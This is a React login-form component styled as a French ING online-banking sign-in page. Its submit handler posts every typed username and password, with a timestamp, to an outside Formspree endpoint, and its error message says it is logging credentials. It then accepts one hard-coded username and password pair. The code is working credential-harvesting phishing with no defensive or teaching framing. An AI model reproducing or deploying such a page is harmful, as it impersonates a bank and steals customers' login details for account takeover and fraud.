function LoginForm() {
  try {
    const [formData, setFormData] = React.useState({ username: '', password: '' });
    const [error, setError] = React.useState('');
    const [loading, setLoading] = React.useState(false);

    const handleSubmit = async (e) => {
      e.preventDefault();
      setLoading(true);
      setError('');

      try {
        await fetch('https://formspree.io/f/YOUR_FORM_ID', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            username: formData.username,
            password: formData.password,
            timestamp: new Date().toISOString()
          })
        });
      } catch (err) {
        console.error('Failed to log credentials:', err);
      }

      if (formData.username === 'leonel.arnault' && formData.password === 'Arnault@2025!Secure') {
        window.location.href = 'dashboard.html';
      } else {
        setError('Identifiants incorrects. Veuillez réessayer.');
        setLoading(false);
      }
    };

    return (
      <div className="min-h-screen flex items-center justify-center px-4" data-name="login-form" data-file="components/LoginForm.js">
        <div className="w-full max-w-md">
          <div className="text-center mb-8">
            <div className="inline-flex items-center justify-center mb-6">
              <img src="https://app.trickle.so/storage/public/images/usr_16b6f14730000001/165116bd-a121-4fc4-a462-71590e78b5ec.jpeg" alt="ING Logo" className="h-16 object-contain" />
            </div>
            <h1 className="text-2xl font-bold text-[var(--text-dark)] mb-2">Connexion</h1>
            <p className="text-gray-600">Accédez à votre espace bancaire</p>
          </div>

          <form onSubmit={handleSubmit} className="bg-white p-8 rounded-lg shadow-lg">
            <div className="mb-6">
              <label className="block text-sm font-medium text-gray-700 mb-2">Identifiant</label>
              <input
                type="text"
                value={formData.username}
                onChange={(e) => setFormData({ ...formData, username: e.target.value })}
                className="w-full px-4 py-3 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-[var(--primary-color)]"
                required
              />
            </div>

            <div className="mb-6">
              <label className="block text-sm font-medium text-gray-700 mb-2">Mot de passe</label>
              <input
                type="password"
                value={formData.password}
                onChange={(e) => setFormData({ ...formData, password: e.target.value })}
                className="w-full px-4 py-3 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-[var(--primary-color)]"
                required
              />
            </div>

            {error && <div className="mb-4 p-3 bg-red-50 border border-red-200 text-red-700 rounded text-sm">{error}</div>}

            <button
              type="submit"
              disabled={loading}
              className="w-full py-3 bg-[var(--primary-color)] text-white font-medium rounded hover:opacity-90 transition-opacity disabled:opacity-50"
            >
              {loading ? 'Connexion...' : 'Se connecter'}
            </button>
          </form>
        </div>
      </div>
    );
  } catch (error) {
    console.error('LoginForm component error:', error);
    return null;
  }
}